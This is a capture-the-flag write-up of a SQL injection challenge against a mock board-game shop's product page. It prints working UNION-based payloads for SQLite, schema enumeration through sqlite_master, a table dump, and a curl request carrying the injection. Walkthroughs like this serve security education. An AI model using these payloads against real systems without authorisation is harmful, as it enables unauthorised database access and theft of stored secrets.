---
title: "Boxed"
summary: "The id parameter of a product page is concatenated without quotes into a SQLite query: UNION injection, schema enumeration and a dump of a hidden internal_skus table that holds the secret."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> **Guildhall Games** is a friendly local board-game shop. Every game has its own product page, pulled up by an item number in the URL. **That lookup trusts the number more than it should.** Find what they haven't announced yet.

The hint ("trusts the number more than it should") points at the `id` parameter: a numeric value used as-is inside a SQL query = **SQL injection**.

## Recon

- **PHP** backend, product pages at `/game.php?id=N`.
- The shop lists 10 titles (ids 1–10). Brute-forcing ids directly (0, 11, 50, 100…) reveals **no** hidden product: this is not a simple sequential IDOR.

### Detecting the injection

```
id=1            -> "Brass: Birmingham"
id=1 AND 1=2    -> (empty)       # the condition breaks the result
id=0 OR 1=1     -> "Brass: ..." # a true boolean returns a row
```

Numeric injection confirmed (no quotes around `id`).

### Fingerprint and columns

```
1 ORDER BY 6    -> OK
-1 UNION SELECT 1,2,3,4,5,6,7 -> the <h1> shows "2"
-1 UNION SELECT 1,sqlite_version(),3,4,5,6,7  -> 3.46.1
```

**7 columns**, **column 2** is reflected in the `<h1>`, DBMS = **SQLite 3.46.1**.

> SQLite gotcha: a `0x...` literal is interpreted as an **integer**, not a hex blob. Use single quotes (`'table'`) or `char()` for strings.

### Schema enumeration

```sql
-1 UNION SELECT 1,group_concat(name,','),3,4,5,6,7
   FROM sqlite_master WHERE type='table'
-- => games, internal_skus
```

The `games` table has no "published" column: the unannounced content lives in **`internal_skus`**.

## Exploitation

Dumping the hidden table through the UNION:

```sql
-1 UNION SELECT 1,
   group_concat(id||':'||codename||'='||sku, char(10)),
   3,4,5,6,7 FROM internal_skus
```

Result:

```
1:vendor-portal-key=WEBVERSE{REDACTED}
```

Typical curl request:

```bash
curl -sk --get 'https://<host>/game.php' \
  --data-urlencode "id=-1 UNION SELECT 1,sku,3,4,5,6,7 FROM internal_skus"
```

## Recap

**Chain:** `id` of `/game.php?id=N` concatenated without quotes → **numeric SQLi** → 7-column UNION (col. 2 reflected in the `<h1>`) → `sqlite_master` enumeration → hidden `internal_skus` table → dump of the `sku` column → flag.
